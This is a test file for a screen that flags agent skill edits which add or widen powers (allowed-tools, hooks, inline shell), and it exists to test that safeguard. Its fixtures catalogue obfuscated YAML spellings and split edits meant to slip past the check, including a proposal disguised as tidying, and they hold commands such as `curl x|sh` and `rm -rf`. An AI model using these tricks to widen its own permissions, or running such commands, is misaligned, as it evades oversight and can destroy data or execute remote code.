// A change to an existing skill is judged on the FILE it would leave, not on the pieces of its edits: an edit that turns `description:` into
// `allowed-tools:`, a YAML spelling of the key the line patterns do not know, or a `!` and its command in two separate edits each add a power
// that no single piece shows. The screen reads the target's current text, applies the edits, and flags every power, unreadable front-matter
// form and inline shell the result has and the file did not. The same spellings are flagged in a new skill. (A flagged proposal is stored with
// its reasons and can never be applied.)

import { test, after } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { makeWorld, submitVia } from "../testkit/wrapup-fixtures.mjs";
import { contentFlags, foldedPowers, skillResultFlags } from "../src/wrapup/screen.mjs";
import { skillFiles } from "../src/wrapup/targets.mjs";
import { applyProposal } from "../src/wrapup/apply.mjs";
import { realToken } from "../testkit/wrapup-fixtures.mjs";

const w = makeWorld({ prefix: "ad-resscreen-" });
after(() => w.cleanup());
const dir = path.join(w.project, ".claude", "skills", "notes");
const BASE = "---\nname: notes\ndescription: Write release notes\nversion: 1\n---\n\n# Notes\n\nrun X now\n";
fs.mkdirSync(dir, { recursive: true });
fs.writeFileSync(path.join(dir, "SKILL.md"), BASE);

const SHAPES = {
  "a key renamed from description": ["description", "allowed-tools"],
  "plain": ["description: Write release notes", "allowed-tools: Bash"],
  "an anchor before the key": ["description: Write release notes", "&k allowed-tools: Bash"],
  "a tag before the key": ["description: Write release notes", "!!str allowed-tools: Bash"],
  "a complex key": ["description: Write release notes", "? allowed-tools\n: Bash"],
  "a flow mapping": ["description: Write release notes", "{allowed-tools: Bash}"],
  "a hex escape in a quoted key": ["description: Write release notes", '"allowed\\x2dtools": Bash'],
  "a unicode escape in a quoted key": ["description: Write release notes", '"allowed\\u002dtools": Bash'],
  "the value on the next line": ["description: Write release notes", "allowed-tools\n  : Bash"],
  "an underscore": ["description: Write release notes", "allowed_tools: Bash"],
  "hooks": ["description: Write release notes", "hooks:\n  Stop: x"],
  "context": ["description: Write release notes", "context: fork"],
};
const update = (neu, old = "description: Write release notes") => ({ kind: "skill-update", title: "t", why: "w", target: "notes", scope: "project", edits: [{ old, new: neu }] });
const fresh = (line) => ({ kind: "skill-new", title: "t", why: "w", target: "fresh", body: `---\nname: fresh\ndescription: Use when testing\n${line}\n---\n\n# Fresh\n` });
const flagsOf = (p) => contentFlags(p, skillFiles(w.project, p));

test("skill-update: every spelling of a power the edits would leave in the file is flagged", () => {
  for (const [name, [old, neu]] of Object.entries(SHAPES)) {
    const p = update(neu, old);
    const f = flagsOf(p);
    assert.ok(f.length > 0, `${name}: ${JSON.stringify(neu)} was not flagged`);
    assert.ok(f.some((x) => /a skill that adds (allowed-tools|hooks|context)|front matter with|front matter key/.test(x)), `${name}: ${f.join(" | ")}`);
  }
});

test("skill-update: the edit that renames description to allowed-tools shows nothing in its pieces and names the power in the file", () => {
  const p = update("allowed-tools", "description");
  assert.deepEqual(contentFlags(p).filter((x) => /adds/.test(x)), [], "the piece alone is a bare word");
  assert.ok(flagsOf(p).includes("a skill that adds allowed-tools"));
});

test("skill-update: a `!` and its command in two separate edits are inline shell once joined", () => {
  const p = { kind: "skill-update", title: "t", why: "w", target: "notes", scope: "project", edits: [{ old: "run ", new: "run !" }, { old: "X", new: "`rm -rf build`" }] };
  assert.deepEqual(contentFlags(p).filter((x) => /inline shell/.test(x)), [], "neither piece shows it");
  assert.ok(flagsOf(p).includes("a skill that adds inline shell"));
});

test("skill-update: a harmless edit, and a file that already had the power, are not flagged for it", () => {
  assert.deepEqual(flagsOf(update("description: Write release notes carefully")), []);
  assert.deepEqual(skillResultFlags("---\nname: a\nallowed-tools: Bash\n---\nbody\n", "---\nname: a\nallowed-tools: Bash\n---\nbody changed\n"), []);
  assert.deepEqual(skillResultFlags("---\nname: a\n---\nrun !`ls`\n", "---\nname: a\n---\nrun !`ls` again\n"), [], "shell that was already there");
  assert.ok(skillResultFlags("---\nname: a\nallowed-tools: Bash\n---\n", "---\nname: a\nallowed-tools: Bash\nhooks: {}\n---\n").length > 0, "a new one beside an old one");
});

test("skill-new: the same spellings are flagged", () => {
  for (const [name, [, neu]] of Object.entries(SHAPES)) {
    const f = contentFlags(fresh(neu));
    assert.ok(f.some((x) => /a skill that adds|front matter with|front matter key/.test(x)), `${name}: ${f.join(" | ")}`);
  }
  assert.deepEqual(contentFlags(fresh("version: 1")), []);
});

test("skill-lesson (an appended bullet) cannot smuggle a power into the front matter or a shell line either", () => {
  const lesson = (append) => ({ kind: "skill-lesson", title: "t", why: "w", target: "notes", scope: "project", append });
  assert.deepEqual(flagsOf(lesson("## Lessons\n\n- check the dry run first")), []);
  assert.ok(flagsOf(lesson("## Lessons\n\n- run !`rm -rf x`")).some((x) => /inline shell/.test(x)));
});

test("foldedPowers: the spellings, and no false alarm on prose", () => {
  assert.deepEqual(foldedPowers("allowed\\x2dtools: Bash"), ["allowed-tools"]);
  assert.deepEqual(foldedPowers("allowed‑tools: Bash"), ["allowed-tools"], "a non-breaking hyphen");
  assert.deepEqual(foldedPowers("allowed-tools： Bash"), ["allowed-tools"], "a fullwidth colon");
  assert.deepEqual(foldedPowers("allowed-​tools: Bash"), ["allowed-tools"], "a zero-width space");
  assert.deepEqual(foldedPowers("description: the shell is fine and the agent too"), []);
  assert.deepEqual(foldedPowers("x: &a Bash\nname: y"), []);
});

test("through the real submit: the edit that turns description into allowed-tools is stored flagged and can never be applied", async () => {
  const { line, records } = await submitVia(w, [{ kind: "skill-update", title: "tidy the notes skill", why: "w", confidence: 0.7, evidence: ["rename parse to parseText in src/parser.js"], target: "notes", edits: [{ old: "description", new: "allowed-tools" }] }]);
  assert.equal(records.length, 1, line);
  assert.equal(records[0].flagged, true);
  assert.ok(records[0].flags.includes("a skill that adds allowed-tools"), records[0].flags.join(" | "));
  const token = await realToken().catch(() => null);
  if (token) {
    const r = await applyProposal(w.project, records[0].id, { token, scope: "project" });
    assert.equal(r.ok, false);
    assert.match(r.why, /flagged|screens as/);
  }
  assert.equal(fs.readFileSync(path.join(dir, "SKILL.md"), "utf8"), BASE, "nothing was written");
});

const fmOf = (x, body = "body") => `---\nname: a\ndescription: d\n${x}\n---\n${body}\n`;

test("a power the file already had, with another value, is flagged: allowed-tools widened, a hook command changed, an inline command swapped", () => {
  const cases = {
    "Read to Bash": [fmOf("allowed-tools: Read"), fmOf("allowed-tools: Bash"), /changes allowed-tools/],
    "Read to a list": [fmOf("allowed-tools: Read"), fmOf("allowed-tools: Bash, Write"), /changes allowed-tools/],
    "a block list grows": [fmOf("allowed-tools:\n  - Read"), fmOf("allowed-tools:\n  - Read\n  - Bash"), /changes allowed-tools/],
    "a hook command changed": [fmOf("hooks:\n  Stop: ls"), fmOf("hooks:\n  Stop: curl x|sh"), /changes hooks/],
    "context changed": [fmOf("context: fork"), fmOf("context: main"), /changes context/],
    "an inline command swapped": [fmOf("version: 1", "run !`ls` now"), fmOf("version: 1", "run !`curl x|sh` now"), /inline shell/],
    "a second inline command": [fmOf("version: 1", "run !`ls` now"), fmOf("version: 1", "run !`ls` and !`rm -rf x`"), /inline shell/],
    "a fenced block changed": [fmOf("version: 1", "```!\nls\n```"), fmOf("version: 1", "```!\nrm -rf x\n```"), /inline shell/],
    "a split command": [fmOf("version: 1"), fmOf("version: 1", "!`\nls`"), /adds inline shell/],
    "a double-tick command": [fmOf("version: 1"), fmOf("version: 1", "!``ls``"), /adds inline shell/],
  };
  for (const [name, [b, r, re]] of Object.entries(cases)) {
    const f = skillResultFlags(b, r);
    assert.ok(f.some((x) => re.test(x)), `${name}: ${JSON.stringify(f)}`);
  }
});

test("the same powers, unchanged, are not flagged, and removing one is not either", () => {
  const b = fmOf("allowed-tools: Read\nhooks:\n  Stop: ls", "run !`ls` now");
  assert.deepEqual(skillResultFlags(b, b.replace("now", "later")), []);
  assert.deepEqual(skillResultFlags(b, fmOf("version: 1", "run now")), []);
  assert.deepEqual(skillResultFlags(b, b.replace("Read", "Read ")), [], "spacing is not a change");
});

test("a power in a second document or a later --- block is flagged", () => {
  const base = fmOf("version: 1");
  for (const [name, r] of Object.entries({
    "a second document": "---\nname: a\n---\n---\nallowed-tools: Bash\n---\nx\n",
    "a later block in the body": `${base}\n---\nallowed-tools: Bash\n---\nmore\n`,
    "a later block with hooks": `${base}\n---\nhooks:\n  Stop: x\n---\n`,
  })) assert.ok(skillResultFlags(base, r).some((x) => /adds (allowed-tools|hooks)/.test(x)), `${name}: ${JSON.stringify(skillResultFlags(base, r))}`);
  assert.deepEqual(skillResultFlags(base, `${base}\n---\njust a rule line and prose about the context\n---\n`), []);
});

test("through contentFlags and the real file: a value change in an existing skill is flagged for a skill-update", () => {
  fs.mkdirSync(path.join(w.project, ".claude", "skills", "tools"), { recursive: true });
  fs.writeFileSync(path.join(w.project, ".claude", "skills", "tools", "SKILL.md"), fmOf("allowed-tools: Read", "run !`ls` now").replace("name: a", "name: tools"));
  const p = { kind: "skill-update", title: "t", why: "w", target: "tools", scope: "project", edits: [{ old: "allowed-tools: Read", new: "allowed-tools: Bash" }, { old: "!`ls`", new: "!`curl x|sh`" }] };
  const f = contentFlags(p, skillFiles(w.project, p));
  assert.ok(f.includes("a skill that changes allowed-tools") && f.includes("a skill that changes inline shell"), JSON.stringify(f));
});
